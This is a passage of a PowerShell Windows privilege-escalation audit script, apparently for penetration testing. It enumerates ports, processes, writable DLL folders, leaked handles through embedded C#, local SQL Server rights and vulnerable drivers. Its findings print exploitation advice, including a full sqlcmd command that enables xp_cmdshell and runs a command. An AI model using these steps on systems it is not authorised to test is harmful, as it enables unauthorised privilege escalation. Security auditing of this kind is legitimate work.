$wl = @(); $ws = @(); $nsys = 0
foreach ($po in @($wide.Keys | Sort-Object { [int]$_ })) {
  # a dynamic port (49152 and up) of a Windows process, or of a process this logon cannot name, is RPC plumbing
  if ($po -match $dullp -or ([int]$po -ge 49152 -and $wide[$po] -match '(?i)^(svchost|lsass|wininit|services|spoolsv|System|\s*\()')) { $nsys++; $wl += "$po $($wide[$po]) [Windows]"; continue }
  $wl += "$po $($wide[$po])$(if ($PH[$po]) { " [$($PH[$po])]" })"
  $nm = ''; if ($PH[$po]) { $nm = " [$($PH[$po])]" } elseif ("$($wide[$po])" -match '^([^\s(]+)') { $nm = " $($matches[1])" }
  $ws += "$po$nm"
}
if ($ws.Count) { Inf "ports open to the network: $((Cap $ws 40) -join ', ')$(if ($nsys) { "  ($nsys Windows ports not listed)" }). A port your scan did not show is behind the firewall: forward it" }
if ($wl.Count) { Det 'every listening port with its process:'; DInd $wl }
$us = @(); $ul = @()
foreach ($po in @($udp.Keys | Sort-Object { [int]$_ })) {
  $ul += "$po $($udp[$po])$(if ($UH[$po]) { " [$($UH[$po])]" })"
  if ($UH[$po] -or ([int]$po -lt 49152 -and $udp[$po] -notmatch '(?i)^(svchost|lsass|System|dns|\s*\()' -and $po -notmatch '^(123|137|138|500|1900|3702|4500|5050|5353|5355)$')) { $un = ''; if ($UH[$po]) { $un = " [$($UH[$po])]" } elseif ("$($udp[$po])" -match '^([^\s(]+)') { $un = " $($matches[1])" }; $us += "$po$un" }
}
if ($us.Count) { Inf "UDP services of this host (a TCP scan does not show them: nmap -sU -p <port> from Kali): $((Cap $us 15) -join ', ')" }
if ($ul.Count) { Det 'every UDP port with its process:'; DInd $ul }

# processes of other accounts
$WINPROC = '(?i)^(System Idle Process|System|Registry|Secure System|Memory Compression|MemCompression|smss|csrss|wininit|winlogon|services|lsass|lsaiso|lsm|svchost|fontdrvhost|dwm|spoolsv|MsMpEng|NisSrv|MpDefenderCoreService|MpCmdRun|SecurityHealth\w+|Search\w+|sihost|taskhostw?|taskeng|ctfmon|explorer|RuntimeBroker|\w+ExperienceHost|TextInputHost|ApplicationFrameHost|SystemSettings\w*|dllhost|conhost|WmiPrvSE|WmiApSrv|WUDFHost|dasHost|audiodg|msdtc|VSSVC|sppsvc|SgrmBroker|LogonUI|userinit|unsecapp|TrustedInstaller|TiWorker|MoUsoCoreWorker|usocoreworker|CompPkgSrv|smartscreen|backgroundTaskHost|LockApp|wlms|vmtoolsd|vm3dservice|VGAuthService|vmacthlp|VBoxService|VBoxTray|rdpclip|wsmprovhost|winrshost|msedge\w*|MicrosoftEdge\w*|OneDrive\w*|Widgets?\w*|PhoneExperienceHost|UserOOBEBroker|AggregatorHost|uhssvc|dfsrs?|dfssvc|dns|ismserv|Microsoft\.ActiveDirectory\.WebServices|ntfrs|certsrv|inetinfo|w3wp|snmp|wermgr|WerFault|CExecSvc|sshd|ssh-agent|slui|mqsvc|vds|wbengine|msiexec|consent|osk|utilman|tabtip|TabTip32|PresentationFontCache|IntelCpHDCPSvc|igfx\w+|cmd|powershell|pwsh|tasklist|netstat|cloudbase-init|ec2\w*|amazon-ssm-agent|ssm-agent-worker|vmms|vmcompute|vmwp|NgcIso|CredentialEnrollmentManager|GameBar\w*|crashpad_handler|identity_helper|ShellHost|backgroundTransferHost|WindowsTerminal|OpenConsole|Taskmgr|mmc|ServerManager|LsaIso|WaaSMedicAgent|SystemSettingsBroker|DataExchangeHost|AppVShNotify|WinStore\.App|Microsoft\.\w+|MSASCuiL?|MSMQ|tzsync|wsqmcons|sdiagnhost|DeviceCensus|CompatTelRunner|MusNotif\w*|upfc|WMIADAP|WMIC|EoAExperiences|Narrator|atbroker|RdpSa\w*|tstheme|TSTheme|rdpinput|rdpshell|TabTip|ShellAppRuntime|FileCoAuth|SDXHelper|msteams\w*|ms-teams\w*)(\.exe)?$'
$others = @(); $anyone = @()
foreach ($p in $procs) {
  # no owner list at all: a program outside Windows is listed with its account unknown, and nothing is guessed about it
  if (-not $script:OwnOk) { if ($p.Name -notmatch $WINPROC -and $p.ProcessId -ne $PID) { $anyone += $p.Name }; continue }
  # a process that started after the tasklist call has no owner here: it is left out, not guessed
  if (-not $own.ContainsKey("$($p.ProcessId)")) { continue }
  $o = $own["$($p.ProcessId)"]; if ((Mine $o) -or $p.ProcessId -eq $PID -or $p.ProcessId -le 4) { continue }
  $lab = "process $($p.Name) (pid $($p.ProcessId), runs as $(if ($o -and $o -ne 'N/A') { $o } else { 'another account' }))"
  if ($p.ExecutablePath -and $p.ExecutablePath -notmatch $WINRX -and -not $AdminFull -and -not $script:SvcExe.ContainsKey($p.ExecutablePath.ToLower())) { Pin "`"$($p.ExecutablePath)`"" $lab 1 }
  if ($p.Name -notmatch $WINPROC) { $others += "$($p.Name)$(if ($o -and $o -ne 'N/A') { " ($o)" })" }
}
$others = @($others | Sort-Object -Unique)
if ($others.Count) { Inf "programs that run as another account and are not part of Windows: $((Cap $others 50) -join ', ')" }
$anyone = @($anyone | Sort-Object -Unique)
if ($anyone.Count) { Inf "programs that are not part of Windows, account not readable here: $((Cap $anyone 50) -join ', ')" }

# a program folder you can write (PrivescCheck: Modifiable Apps). A DLL the program loads from its own folder, or a swapped program,
# runs in the account that starts it: [VULN] when a service, a task or a process of another account starts a program from that folder
function RunFrom($d) { $k = "$($d.TrimEnd('\'))\".ToLower(); foreach ($e in $script:RunBy.Keys) { if ($e.StartsWith($k)) { return "$e ($($script:RunBy[$e]))" } }; $null }
if (-not $AdminFull) {
  $pfd = @(); foreach ($p in $progs) { $il2 = Expand "$($p.InstallLocation)".Trim('"', ' '); if ($il2 -match '^[A-Za-z]:\\' -and $il2 -notmatch $WINRX) { $pfd += $il2.TrimEnd('\') } }
  $pfd += @($script:UDirs | Where-Object { $_ -match '(?i)^[A-Za-z]:\\[^\\]+$' -or $_ -match '(?i)^[A-Za-z]:\\(Program Files( \(x86\))?|ProgramData)\\[^\\]+$' })
  $pfd = @($pfd | Where-Object { $_ -and $_ -notmatch '(?i)^[A-Za-z]:\\(Users|Windows|PerfLogs|\$Recycle\.Bin|System Volume Information|Recovery)$' -and (Test-Path -LiteralPath $_) } | Sort-Object -Unique)
  $nf = 0
  foreach ($d in $pfd) {
    $w = AclWrite $d; if (-not $w) { continue }
    $rf = RunFrom $d
    if ($rf) { Hi 'Writable program folder' "you can write the program folder $d ($w), and another account starts $rf from it: plant a DLL that program loads from its folder, or swap the program, then restart it" }
    else { $nf++; $t = "you can write the program folder $d ($w): a program in it that another account or an admin starts runs your DLL"; if ($nf -le 6) { Mid $t } else { Det "[+] $t" } }
  }
  if ($nf -gt 6) { Inf "$($nf - 6) more program folders you can write: in the lists file" }
}

# plugin and DLL folders that a program loads a DLL from: product | folder | when it loads them
$PLUG = @(
  @('Notepad++', "$env:ProgramFiles\Notepad++\plugins", 'when anyone starts Notepad++, in that account'),
  @('Notepad++', "${env:ProgramFiles(x86)}\Notepad++\plugins", 'when anyone starts Notepad++, in that account'),
  @('Snort', "$SD\Snort\lib\snort_dynamicpreprocessor", 'when Snort starts, in the account of its service or task'),
  @('Snort', "$SD\Snort\lib\snort_dynamicengine", 'when Snort starts, in the account of its service or task'),
  @('Lenovo TrackPoint Quick Menu (CVE-2025-1729)', "$env:ProgramData\Lenovo\TPQM\Assistant", 'as hostfxr.dll when the daily task Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask starts TPQMAssistant.exe, in the account of the user who is logged on'),
  @('Narrator speech', "$WIN\System32\speech_onecore\engines\tts", 'as msttsloc_onecoreenus.dll (the name follows the language) when Narrator starts; Ctrl+Win+Enter at the logon screen starts it as SYSTEM'),
  @('Narrator speech (older builds)', "$WIN\System32\speech\engine\tts", 'as msttslocenus.dll (the name follows the language) when Narrator starts; Ctrl+Win+Enter at the logon screen starts it as SYSTEM')
)
# a portable or copied Notepad++ outside Program Files has its own plugins folder; Snort may name another folder in its config
foreach ($n in @($script:UFiles -match '(?i)\\notepad\+\+\.exe$')) { $PLUG += , @('Notepad++', "$(Split-Path -Parent $n)\plugins", 'when anyone starts that copy of Notepad++, in that account') }
foreach ($c in @(Files @("$SD\Snort\etc\snort.conf"))) { foreach ($l in @(Get-Content -LiteralPath $c.FullName | Where-Object { $_ -match '^\s*dynamic(preprocessor|engine)\s+directory\s+(\S+)' })) { if ($l -match 'directory\s+(\S+)') { $PLUG += , @('Snort', ($matches[1] -replace '/', '\'), 'when Snort starts, in the account of its service or task') } } }
$seenp = @{}
foreach ($r in $PLUG) {
  $d = $r[1]; if ($seenp.ContainsKey($d.ToLower()) -or -not (Test-Path -LiteralPath $d)) { continue }; $seenp[$d.ToLower()] = 1
  $w = $null; if (-not $AdminFull) { $w = AclWrite $d }
  if (-not $w) { Det "$($r[0]) DLL folder, not writable: $d"; continue }
  $rf = RunFrom (Split-Path -Parent $d); if (-not $rf -and $r[0] -eq 'Snort') { $rf = RunFrom "$SD\Snort" }
  $t = "you can write the $($r[0]) DLL folder $d ($w): a DLL there loads $($r[2])"
  if ($rf) { Hi 'Plugin DLL folder' "$t; another account runs $rf" } else { Mid $t }
}

# printer drivers: the spooler (SYSTEM) loads their DLLs. A third-party driver DLL or driver folder you can change runs as SYSTEM
$pdl = @(Files @("$WIN\System32\spool\drivers\x64\3\*.dll", "$WIN\System32\spool\drivers\W32X86\3\*.dll"))
foreach ($f in $pdl) {
  $co = "$($f.VersionInfo.CompanyName)"; if ($co -match '(?i)^Microsoft') { continue }
  $w = $null; if (-not $AdminFull) { $w = CanWrite $f.FullName }
  if ($w) { Hi 'Printer driver DLL' "printer driver DLL $($f.FullName) ($co): you can change it ($w), the spooler loads it as SYSTEM" } else { Det "printer driver DLL of $(if ($co) { $co } else { 'an unknown company' }): $($f.FullName)" }
}
foreach ($d in @(Get-ChildItem -LiteralPath $env:ProgramData -Force | Where-Object { $_.PSIsContainer -and $_.Name -match '(?i)(ricoh|canon|epson|brother|xerox|lexmark|kyocera|konica|sharp|toshiba|_drv|printer)' })) {
  if ($AdminFull) { continue }
  foreach ($f in @(Get-ChildItem -LiteralPath $d.FullName -Recurse -Force -Filter *.dll | Select-Object -First 200)) { $w = CanWrite $f.FullName; if ($w) { Mid "printer support DLL you can change: $($f.FullName) ($w): a print process may load it as SYSTEM (as in CVE-2019-19363)"; break } }
}
# a WSUS server: approving an update for a computer runs it as SYSTEM there; the database rights decide who may
$ws = 'HKLM:\SOFTWARE\Microsoft\Update Services\Server\Setup'
if (Test-Path -LiteralPath $ws) { Inf "note, this is a WSUS server (database $(Reg $ws 'SqlServerName')): whoever may write SUSDB or approve updates runs a program as SYSTEM on every client" }

# Node.js and Electron walk up to the drive root for a missing module: C:\node_modules\<name> loads in a node or Electron program of another account
if (-not $AdminFull) {
  $nm = "$SD\node_modules"
  $nw = if (Test-Path -LiteralPath $nm) { AclWrite $nm } else { $x = AclWrite "$SD\" 4; if ($x) { "$x may create it" } }
  $nodes = @($script:RunBy.Keys | Where-Object { $_ -match '\\node\.exe$' -or (Test-Path -LiteralPath "$(Split-Path -Parent $_)\resources\app.asar") })
  if ($nw -and $nodes.Count) { Mid "you can plant $nm ($nw), and another account runs $((Cap $nodes 3) -join ', '): a module it requires and does not ship (Procmon: NAME NOT FOUND under $nm) runs your code" }
  elseif ($nw) { Det "$nm can be planted ($nw); no node or Electron program of another account was seen" }
}

# CPython on Windows looks for its standard library landmark (Lib\os.py) two folders above python.exe when pybuilddir.txt is absent:
# for C:\Program Files\Python314\python.exe that is C:\Lib\os.py. A user who may create C:\Lib makes a privileged python.exe load their os.py
if (-not $AdminFull) {
  $pys = @(); foreach ($p in $progs) { $il2 = Expand "$($p.InstallLocation)".Trim('"', ' '); if ($il2 -and (Test-Path -LiteralPath "$il2\python.exe")) { $pys += "$($il2.TrimEnd('\'))\python.exe" } }
  $pys += @($script:RunBy.Keys | Where-Object { $_ -match '\\python[0-9.]*\.exe$' })
  foreach ($py in @($pys | Sort-Object -Unique)) {
    $pd = Split-Path -Parent $py; if (Test-Path -LiteralPath "$pd\pybuilddir.txt") { continue }
    $top = Split-Path -Parent (Split-Path -Parent $pd); if (-not $top) { $top = [IO.Path]::GetPathRoot($pd) }; $top = $top.TrimEnd('\')
    if (Test-Path -LiteralPath "$top\Lib\os.py") { continue }
    $x = AclWrite "$top\" 4; if (-not $x) { continue }
    $rb = RunFrom $pd
    $t = "you may create $top\Lib\os.py ($x), the landmark that $py looks for two folders up (CPython landmark search): a python.exe started by another account runs your os.py"
    if ($rb) { Hi 'CPython os.py landmark' "$t; another account runs $rb" } else { Mid $t }
  }
}

# named pipes that are not part of a fresh Windows: a pipe of a privileged program is an IPC surface (impersonation, weak DACL, first-instance race).
# The baseline holds the pipes of fresh Server 2012 R2 and Server 2025 labs, the Windows client ones, VMware Tools and the per-process pipes of browsers and .NET
$PIPEBASE = '(?i)^(InitShutdown|lsass|ntsvcs|scerpc|epmapper|LSM_API_service|eventlog|atsvc|wkssvc|srvsvc|spoolss|trkwks|samr|lsarpc|netlogon|winreg|browser|netdfs|ROUTER|keysvc|efsrpc|tapsrv|W32TIME_ALT|MsFteWds|SearchTextHarvester|Ctx_WinStation_API_service|TermSrv_API_service|SessEnvPublicRpc|DAV RPC SERVICE|openssh-ssh-agent|vgauth-service|Winsock2\\CatalogChangeListener-.*|ProtectedPrefix\\.*|PSHost\..*|RpcProxy\\.*|PIPE_EVENTROOT\\.*|LOCAL\\.*|Sessions\\.*|iislogpipe.*|IISFCGI-.*|dotnet-diagnostic-.*|mojo\..*|chrome\..*|crashpad_.*|cubeb-pipe-.*|uxd_.*|GoogleCrashServices\\.*|gecko-crash-server-pipe\..*|AppContracts_.*|Winsock2\\.*)$'
$pipes = @()
if ($Full) { try { $pipes = @([IO.Directory]::GetFiles('\\.\pipe\') | ForEach-Object { $_ -replace '^\\\\\.\\pipe\\', '' }) } catch { $pipes = @() } }
else { try { $pipes = @(Get-ChildItem '\\.\pipe\' -ErrorAction SilentlyContinue | ForEach-Object { "$($_.Name)" }) } catch { $pipes = @() } }
if ($pipes.Count) {
  $np = @($pipes | Where-Object { $_ -notmatch $PIPEBASE } | Sort-Object -Unique)
  foreach ($p in $np) { foreach ($r in $KP) { if ($p -match "(?i)$($r[0])") { Inf "named pipe $p belongs to a product of the table above: $(Cut $r[2] 120)"; break } } }
  if ($np.Count) { Det "named pipes outside a fresh Windows ($($np.Count)): $($np -join ', ')" }
} else { NotRead 'the list of named pipes' 'Get-ChildItem \\.\pipe\ from another shell' }

# leaked handles: a handle in one of your processes that points at a process, thread or token of another account (a privileged program
# started yours and passed it on, or opened it with too many rights). The system handle table is read with NtQuerySystemInformation;
# only Process, Thread and Token handles are copied and asked (a file or pipe handle can hang a query). C# 2 syntax: PowerShell 2 compiles it
$LEAKCS = @'
using System; using System.Collections.Generic; using System.Runtime.InteropServices; using System.Security.Principal;
public class WcLeak {
  [StructLayout(LayoutKind.Sequential)] struct HE { public IntPtr Obj; public IntPtr Pid; public IntPtr Handle; public uint Access; public ushort Creator; public ushort Type; public uint Attr; public uint Res; }
  [DllImport("ntdll.dll")] static extern int NtQuerySystemInformation(int c, IntPtr b, int l, out int r);
  [DllImport("kernel32.dll")] static extern IntPtr OpenProcess(uint a, bool i, int pid);
  [DllImport("kernel32.dll")] static extern bool DuplicateHandle(IntPtr sp, IntPtr sh, IntPtr tp, out IntPtr th, uint a, bool i, uint o);
  [DllImport("kernel32.dll")] static extern IntPtr GetCurrentProcess();
  [DllImport("kernel32.dll")] static extern IntPtr GetCurrentThread();
  [DllImport("kernel32.dll")] static extern int GetCurrentProcessId();
  [DllImport("kernel32.dll")] static extern bool CloseHandle(IntPtr h);
  [DllImport("kernel32.dll")] static extern int GetProcessId(IntPtr h);
  [DllImport("kernel32.dll")] static extern int GetProcessIdOfThread(IntPtr h);
  [DllImport("advapi32.dll")] static extern bool OpenProcessToken(IntPtr p, uint a, out IntPtr t);
  [DllImport("advapi32.dll")] static extern bool GetTokenInformation(IntPtr t, int c, IntPtr b, int l, out int r);
  static string TokSid(IntPtr t) {
    int r; IntPtr b = Marshal.AllocHGlobal(512); string s = null;
    if (GetTokenInformation(t, 1, b, 512, out r)) { try { s = new SecurityIdentifier(Marshal.ReadIntPtr(b)).Value; } catch { s = null; } }
    Marshal.FreeHGlobal(b); return s;
  }
  static string ProcSid(IntPtr p) { IntPtr t; if (!OpenProcessToken(p, 8, out t)) return null; string s = TokSid(t); CloseHandle(t); return s; }
  static string PidSid(int pid) { IntPtr p = OpenProcess(0x1000, false, pid); if (p == IntPtr.Zero) return null; string s = ProcSid(p); CloseHandle(p); return s; }
  // kind|owner pid|handle|access|target|account of the target; "CUT" when the time limit stopped the read; null when the table is not readable
  public static string[] Find(string mySid, int secs) {
    DateTime end = DateTime.Now.AddSeconds(secs); IntPtr me = GetCurrentProcess(); int myPid = GetCurrentProcessId();
    IntPtr hp, ht, hk; DuplicateHandle(me, me, me, out hp, 0, false, 2); DuplicateHandle(me, GetCurrentThread(), me, out ht, 0, false, 2); OpenProcessToken(me, 8, out hk);
    int len = 0x400000, r = 0; IntPtr buf = IntPtr.Zero;
    while (true) {
      buf = Marshal.AllocHGlobal(len); int st = NtQuerySystemInformation(64, buf, len, out r);
      if (st == unchecked((int)0xC0000004)) { Marshal.FreeHGlobal(buf); len = Math.Max(len * 2, r + 0x10000); if (len > 0x20000000) return null; continue; }
      if (st != 0) { Marshal.FreeHGlobal(buf); return null; }
      break;
    }
    long n = Marshal.ReadIntPtr(buf).ToInt64(); int es = Marshal.SizeOf(typeof(HE)); long first = buf.ToInt64() + IntPtr.Size * 2;
    int tp = -1, tt = -1, tk = -1;
    for (long i = 0; i < n; i++) {
      HE e = (HE)Marshal.PtrToStructure(new IntPtr(first + i * es), typeof(HE));
      if (e.Pid.ToInt64() != myPid) continue;
      if (e.Handle == hp) tp = e.Type; else if (e.Handle == ht) tt = e.Type; else if (e.Handle == hk) tk = e.Type;
    }
    List<string> o = new List<string>(); Dictionary<long, IntPtr> src = new Dictionary<long, IntPtr>();
    for (long i = 0; i < n; i++) {
      if (DateTime.Now > end) { o.Add("CUT"); break; }
      HE e = (HE)Marshal.PtrToStructure(new IntPtr(first + i * es), typeof(HE));
      long pid = e.Pid.ToInt64(); if (pid == myPid || pid <= 4) continue;
      bool isP = (e.Type == tp && tp >= 0), isT = (e.Type == tt && tt >= 0), isK = (e.Type == tk && tk >= 0);
      if (!isP && !isT && !isK) continue;
      // rights that give code execution or a token: process all, create thread, vm write, dup handle, create process; thread all, set context, impersonate; any token
      if (isP && e.Access != 0x1FFFFF && e.Access != 0x1F0FFF && (e.Access & 0xEA) == 0) continue;
      if (isT && e.Access != 0x1FFFFF && e.Access != 0x1F03FF && (e.Access & 0x310) == 0) continue;
      IntPtr sp; if (!src.TryGetValue(pid, out sp)) { sp = OpenProcess(0x40, false, (int)pid); src[pid] = sp; }
      if (sp == IntPtr.Zero) continue;
      IntPtr d; if (!DuplicateHandle(sp, e.Handle, me, out d, 0, false, 2)) continue;
      string kind, target, who;
      if (isP) { kind = "process"; int t = GetProcessId(d); target = "pid " + t; who = ProcSid(d); }
      else if (isT) { kind = "thread"; int t = GetProcessIdOfThread(d); target = "a thread of pid " + t; who = PidSid(t); }
      else { kind = "token"; target = "a token"; who = TokSid(d); }
      CloseHandle(d);
      // an account that cannot be read (an exited process, a handle without query rights) is not reported: no guess
      if (who != null && who != mySid) o.Add(kind + "|" + pid + "|0x" + e.Handle.ToInt64().ToString("X") + "|0x" + e.Access.ToString("X") + "|" + target + "|" + who);
    }
    foreach (IntPtr p in src.Values) if (p != IntPtr.Zero) CloseHandle(p);
    CloseHandle(hp); CloseHandle(ht); CloseHandle(hk); Marshal.FreeHGlobal(buf);
    return o.ToArray();
  }
}
'@
if (-not $AdminFull) {
  $lk = $null
  if ($Full) { try { if (-not ('WcLeak' -as [type])) { Add-Type -TypeDefinition $LEAKCS }; $lk = [WcLeak]::Find($MySid, 15) } catch { $lk = $null } }
  if ($null -eq $lk) { NotRead 'handles that other accounts leaked into your processes (the handle reader needs FullLanguage and Add-Type)' 'from a FullLanguage shell run wincheck again, or Sysinternals handle64.exe -a -p <pid of your process>' }
  else {
    foreach ($l in @($lk)) {
      if ($l -eq 'CUT') { NotRead 'the rest of the system handle table (the 15 second limit was reached)' 'run wincheck again with fewer programs open'; continue }
      $f = $l.Split('|'); $acct = if ($SIDN.ContainsKey($f[5])) { $SIDN[$f[5]] } else { $f[5] }
      Hi 'Leaked handle' "leaked handle: your process $($pn[$f[1]]) (pid $($f[1])) holds $($f[0]) handle $($f[2]) with access $($f[3]) to $($f[4]) of $acct. Use it from that process (inject, or copy the handle with DuplicateHandle) to run code as $acct"
    }
  }
}
# a local SQL Server, asked with the Windows login of this shell and with SELECT only: the role of that login, the logins it may impersonate,
# linked servers, trustworthy databases. Nothing is set, no password is tried, no query goes to a linked server
function SqlQ($cn, $q) {
  $o = @()
  try { $c = $cn.CreateCommand(); $c.CommandText = $q; $c.CommandTimeout = 5; $r = $c.ExecuteReader(); while ($r.Read()) { $row = @(); for ($i = 0; $i -lt $r.FieldCount; $i++) { $row += "$($r.GetValue($i))" }; $o += ($row -join ' | ') }; $r.Close() } catch { }
  $o
}
$sqli = @{}
foreach ($k in 'HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\Instance Names\SQL', 'HKLM:\SOFTWARE\WOW6432Node\Microsoft\Microsoft SQL Server\Instance Names\SQL') {
  $ik = Get-ItemProperty -LiteralPath $k -ErrorAction SilentlyContinue
  if ($ik) { foreach ($sqp in @($ik.PSObject.Properties | Where-Object { $_.Name -notlike 'PS*' })) { $sqli[$sqp.Name] = 1 } }
}
foreach ($sqn in @($sqli.Keys | Sort-Object)) {
  $si = if ($sqn -eq 'MSSQLSERVER') { '(local)' } else { "(local)\$sqn" }
  $sqs = if ($sqn -eq 'MSSQLSERVER') { 'MSSQLSERVER' } else { "MSSQL`$$sqn" }
  $sqa = "$(Reg "HKLM:\SYSTEM\CurrentControlSet\Services\$sqs" 'ObjectName')"; if (-not $sqa) { $sqa = 'its service account' }
  $sqx = $si -replace '^\(local\)', 'localhost'
  if (-not $Full) { Mid "local SQL Server instance ${sqn}: ConstrainedLanguage, not asked from here. Ask it as this login: sqlcmd -S $sqx -E -C -Q `"SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin')`""; continue }
  $cn = $null
  try { $cn = New-Object System.Data.SqlClient.SqlConnection "Server=$si;Integrated Security=SSPI;Connect Timeout=3;Application Name=wincheck"; $cn.Open() } catch { $cn = $null }
  if (-not $cn) { Det "local SQL Server instance ${sqn}: the Windows login of this shell is refused, or the instance is stopped"; continue }
  $sqm = "$(@(SqlQ $cn 'SELECT SYSTEM_USER'))"
  $sysad = ("$(@(SqlQ $cn "SELECT IS_SRVROLEMEMBER('sysadmin')"))" -eq '1')
  $dbs = @(SqlQ $cn 'SELECT name FROM sys.databases WHERE database_id > 4')
  $xpc = "$(@(SqlQ $cn "SELECT CONVERT(int, value_in_use) FROM sys.configurations WHERE name = 'xp_cmdshell'"))"
  $selfsvc = (Mine $sqa) -or ($MyName -match '(?i)^nt service\\mssql')
  if ($sysad -and -not $AdminFull -and -not $selfsvc) { Hi 'MSSQL sysadmin' "the Windows login of this shell ($sqm) is sysadmin on the local SQL Server $sqn, which runs as ${sqa}: xp_cmdshell runs a command as that account (xp_cmdshell is $(if ($xpc -eq '1') { 'on' } else { 'off, sp_configure switches it on' })). sqlcmd -S $sqx -E -C -Q `"EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; EXEC xp_cmdshell 'whoami /priv'`"" }
  else { Mid "the Windows login of this shell opens the local SQL Server $sqn as $sqm$(if ($sysad) { ' (sysadmin)' } else { ' (not sysadmin)' }), service account ${sqa}. Databases: $(if ($dbs.Count) { (Cap $dbs 12) -join ', ' } else { 'only the system ones' }). Read the tables that hold logins: sqlcmd -S $sqx -E -C -Q `"SELECT name FROM <database>.sys.tables`"" }
  if (-not $sysad) {
    $imp = @(SqlQ $cn "SELECT DISTINCT b.name FROM sys.server_permissions a INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id WHERE a.permission_name = 'IMPERSONATE'")
    if ($imp.Count) { Hi 'MSSQL impersonation' "the login $sqm may impersonate these logins of the local SQL Server ${sqn}: $($imp -join ', '). As one of them that is sysadmin (sa), xp_cmdshell runs as ${sqa}: sqlcmd -S $sqx -E -C -Q `"EXECUTE AS LOGIN = '$($imp[0])'; SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin')`"" }
  }
  $lks = @(SqlQ $cn 'SELECT name, data_source FROM sys.servers WHERE is_linked = 1')
  if ($lks.Count) { Mid "linked servers of the local SQL Server ${sqn}: $($lks -join ', '). A query there runs as the login the link maps to: sqlcmd -S $sqx -E -C -Q `"SELECT * FROM OPENQUERY([<linked server>], 'SELECT SYSTEM_USER, IS_SRVROLEMEMBER(''sysadmin'')')`"" }
  $twd = @(SqlQ $cn "SELECT name, SUSER_SNAME(owner_sid) FROM sys.databases WHERE is_trustworthy_on = 1 AND name <> 'msdb'")
  if ($twd.Count -and -not $sysad) { Mid "TRUSTWORTHY databases of the local SQL Server $sqn (name | owner): $($twd -join ', '). A db_owner of one runs a procedure as its owner: with sa as the owner that is sysadmin" }
  try { $cn.Close() } catch { }
}
# .NET programs that a service or another account runs: their code reads back to source, with the passwords and paths in it.
# The file header is read (AssemblyName), the program is not loaded or started
if ($Full) {
  $dnl = @()
  foreach ($e in @(@($script:RunBy.Keys) + @($script:SvcExe.Keys) | Where-Object { $_ -match '\.exe$' -and $_ -notmatch ('(?i)^' + [regex]::Escape($WIN) + '\\') -and $_ -notmatch '(?i)\\(Microsoft SQL Server|Microsoft Office|Windows Defender|Microsoft\.NET|dotnet|WindowsApps|Common Files\\microsoft shared|VMware|Microsoft\\Edge\w*|Microsoft Visual Studio|Windows Kits|PowerShell\\\d)\\' } | Sort-Object -Unique | Select-Object -First 80)) {
    if (-not (Test-Path -LiteralPath $e)) { continue }
    $an = $null; try { $an = [Reflection.AssemblyName]::GetAssemblyName($e) } catch { $an = $null }
    if ($an) { $dnl += "$e$(if ($script:RunBy.ContainsKey($e)) { " (run by $($script:RunBy[$e]))" } else { ' (a service)' })" }
  }
  if ($dnl.Count) { Mid "$($dnl.Count) .NET programs that a service or another account runs: their code reads back to source. Copy one out and open it with dnSpy or ILSpy on a Windows machine; look for passwords, connection strings and the files or pipes it trusts"; Ind (Cap $dnl 8) }
}

Sec '12. Drivers, kernel and patch level'
# drivers with a public exploit that gives kernel read and write to any user who can open the device (names from the LOLDrivers list)
$VD = '(?i)^(capcom|rtcore(32|64)|dbutil_2_3|dbutildrv2|gdrv|asrdrv\d*|asio(2|3)?|asupio|atillk64|iqvw64e?|winring0(x64)?|winio(32|64)?|msio(32|64)|cpuz1\d\d(_x64)?|hevd|mhyprot\d?|procexp152|ene|eneio(64)?|enetechio(64)?|zam64|zamguard64|speedfan|aswarpot|viragt(64)?|kprocesshacker|physmem|rzpnk|truesight|echo_driver|nvoclock|glckio2|bs_(def|hwm|rcio)\w*|amifldrv64|phymemx?(64)?|rwdrv|directio(32|64)?|inpoutx64|lenovodiagnosticsdriver|corsairllaccess\w*|mtcbsv64|kevp64|rtkio\w*|panio)\.sys$'
$tpd = @(); $nstop = 0
# the loaded drivers only: a driver file that is not loaded needs admin rights to start
$drv = @(Wmi Win32_SystemDriver)
# no WMI: the driver keys (type 1 kernel, 2 file system). Start 0, 1 or 2 is counted as loaded: a boot or system driver normally is
$drvReg = $false
if (-not $drv.Count) {
  $drvReg = $true
  foreach ($s in @(Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Services\*' | Where-Object { $_.ImagePath -and ($_.Type -eq 1 -or $_.Type -eq 2) })) {
    $drv += New-Object PSObject -Property @{ Name = $s.PSChildName; PathName = "$($s.ImagePath)"; State = $(if ($s.Start -le 2) { 'Running' } else { 'Stopped' }) }
  }
}
foreach ($s in $drv) {
  $f = ExeOf "$($s.PathName)"; if (-not $f) { continue }
  if ($f -notmatch '^[A-Za-z]:\\') { $f = "$WIN\$($f.TrimStart('\'))" }
  $run = ("$($s.State)" -eq 'Running')
  $leaf = $f -replace '^.*\\', ''
  if ($leaf -match $VD) {
    if ($run) { Ker "the loaded driver $leaf ($($s.Name)) is on the list of drivers with a public kernel exploit: $f" }
    elseif ($Privs.ContainsKey('SeLoadDriverPrivilege')) { Ker "the driver $leaf ($($s.Name)) has a public kernel exploit and you hold SeLoadDriverPrivilege to load it: $f" }
    else { $nstop++ }
  }
  if (-not $run) { continue }
  $i = Get-Item -LiteralPath $f -Force -ErrorAction SilentlyContinue; if (-not $i) { continue }
  if ("$($i.VersionInfo.CompanyName)" -notmatch 'Microsoft') {
    $tpd += "$($i.Name) [$($i.VersionInfo.CompanyName) $($i.VersionInfo.FileVersion)]"
    if (-not $AdminFull) { $w = AclWrite $f; if ($w) { Hi 'Writable loaded driver' "you can change the loaded driver file $f ($w): it loads into the kernel at the next start" } }
  }
}
if ($drv.Count -eq 0) { NotRead 'the list of drivers' 'driverquery /v from another shell' }
elseif ($drvReg) { Det 'drivers read from the registry (WMI is closed): a boot, system or automatic driver is counted as loaded' }
if ($tpd.Count) { Det "loaded drivers not from Microsoft ($($tpd.Count)): $((Cap $tpd 40) -join ', ')" }
if ($nstop) { Det "$nstop more drivers of that list are installed but not loaded: starting one needs admin rights" }

$qfe = @(Wmi Win32_QuickFixEngineering | Where-Object { $_.HotFixID -match '^KB\d+' })
# no WMI: the servicing package names hold the KB numbers (Package_for_KB2919355~...)
if (-not $qfe.Count -and $script:WmiOk -eq $false) {
